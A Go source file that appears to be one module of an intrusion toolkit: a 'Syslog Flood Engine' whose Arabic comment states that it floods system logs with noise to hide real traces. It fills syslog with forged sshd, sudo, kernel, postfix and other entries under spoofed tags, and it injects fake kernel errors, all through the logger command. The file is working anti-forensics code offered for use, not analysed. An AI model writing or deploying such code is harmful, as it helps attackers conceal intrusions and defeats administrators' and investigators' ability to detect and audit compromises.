package core

import (
	"fmt"
	"math/rand"
	"os/exec"
	"strings"
	"sync"
	"time"
)

// ─── Syslog Flood Engine ───────────────────────────────────────
// إغراق سجلات النظام بضوضاء لإخفاء الآثار الحقيقية

type SyslogFloodEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	messages    int64
	rate        time.Duration
	active      bool
	lastFloodAt time.Time
}

var GlobalSyslogFlood *SyslogFloodEngine

var floodMessages = []string{
	"Connection from 10.0.%d.%d port %d",
	"Failed password for invalid user %s from %d.%d.%d.%d port %d ssh2",
	"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=%d.%d.%d.%d",
	"postfix/smtpd[%d]: connect from unknown[%d.%d.%d.%d]",
	"postfix/smtpd[%d]: warning: hostname %s.example.com does not resolve to address %d.%d.%d.%d",
	"named[%d]: client @0x%x %d.%d.%d.%d#%d: query: %s IN A +",
	"named[%d]: error (network unreachable) resolving '%s/AAAA/IN': %d.%d.%d.%d#53",
	"kernel: [%d.%d] nf_conntrack: table full, dropping packet",
	"kernel: [%d.%d] TCP: time wait bucket table overflow",
	"sshd[%d]: Did not receive identification string from %d.%d.%d.%d port %d",
	"sudo:   %s : TTY=pts/%d ; PWD=/root ; USER=root ; COMMAND=/bin/%s",
	"CRON[%d]: (root) CMD (   cd / && run-parts --report /etc/cron.hourly )",
	"systemd-logind[%d]: Failed to abandon session scope: Connection timed out",
	"NetworkManager[%d]: <warn> [%d.%d] device %s: disconnected ( reason '%d' )",
	"dhclient[%d]: DHCPDISCOVER on %s to 255.255.255.255 port 67 interval %d",
	"kernel: [%d.%d] %s: TX timeout - resetting",
	"smartd[%d]: Device: /dev/sda, %d Currently unreadable (pending) sectors",
	"rsyslogd[%d]: imuxsock[pid %d]: begin to drop messages from file /dev/log due to rate-limiting",
}

func InitSyslogFloodEngine() *SyslogFloodEngine {
	s := &SyslogFloodEngine{
		stopCh: make(chan struct{}),
	}
	GlobalSyslogFlood = s
	return s
}

func (sf *SyslogFloodEngine) Start() {
	sf.mu.Lock()
	defer sf.mu.Unlock()
	if sf.running {
		return
	}
	sf.running = true
}

func (sf *SyslogFloodEngine) Stop() {
	close(sf.stopCh)
	sf.mu.Lock()
	sf.running = false
	sf.active = false
	sf.mu.Unlock()
}

func (sf *SyslogFloodEngine) Flood(count int) {
	sf.mu.Lock()
	sf.active = true
	sf.mu.Unlock()

	for i := 0; i < count; i++ {
		select {
		case <-sf.stopCh:
			return
		default:
			sf.sendRandom()
			time.Sleep(time.Duration(100+rand.Intn(900)) * time.Millisecond)
		}
	}

	sf.mu.Lock()
	sf.active = false
	sf.mu.Unlock()
}

func (sf *SyslogFloodEngine) FloodAsync(rate time.Duration) {
	sf.mu.Lock()
	sf.active = true
	sf.rate = rate
	sf.mu.Unlock()

	go func() {
		ticker := time.NewTicker(rate)
		defer ticker.Stop()

		for {
			select {
			case <-sf.stopCh:
				sf.mu.Lock()
				sf.active = false
				sf.mu.Unlock()
				return
			case <-ticker.C:
				sf.sendRandom()
			}
		}
	}()
}

func (sf *SyslogFloodEngine) sendRandom() {
	msg := sf.generateFloodMessage()
	tags := []string{"sshd", "kernel", "systemd", "CRON", "postfix", "named", "sudo", "NetworkManager", "dhclient", "rsyslogd"}
	tag := tags[rand.Intn(len(tags))]

	exec.Command("logger", "-t", tag, msg).Run()

	sf.mu.Lock()
	sf.messages++
	sf.lastFloodAt = time.Now()
	sf.mu.Unlock()
}

func (sf *SyslogFloodEngine) generateFloodMessage() string {
	idx := rand.Intn(len(floodMessages))
	template := floodMessages[idx]

	args := make([]interface{}, 0)
	for i := 0; i < 15; i++ {
		args = append(args, rand.Intn(65535))
	}

	return fmt.Sprintf(template, args[:strings.Count(template, "%")]...)
}

func (sf *SyslogFloodEngine) InjectErrors(count int) {
	for i := 0; i < count; i++ {
		msg := fmt.Sprintf("error: %s failed with status %d", randomErrorComponent(), rand.Intn(255))
		exec.Command("logger", "-t", "kernel", "-p", "kern.err", msg).Run()
		sf.mu.Lock()
		sf.messages++
		sf.mu.Unlock()
	}
}

func randomErrorComponent() string {
	components := []string{
		"sda1", "nvme0n1", "eth0", "usb_device", "drm",
		"i2c", "acpi", "scsi", "ata", "ext4",
	}
	return components[rand.Intn(len(components))]
}

func (sf *SyslogFloodEngine) IsActive() bool {
	sf.mu.RLock()
	defer sf.mu.RUnlock()
	return sf.active
}

func (sf *SyslogFloodEngine) GetStats() map[string]interface{} {
	sf.mu.RLock()
	defer sf.mu.RUnlock()
	return map[string]interface{}{
		"running":      sf.running,
		"active":       sf.active,
		"messages":     sf.messages,
		"rate":         sf.rate.String(),
		"last_flood":   sf.lastFloodAt,
	}
}
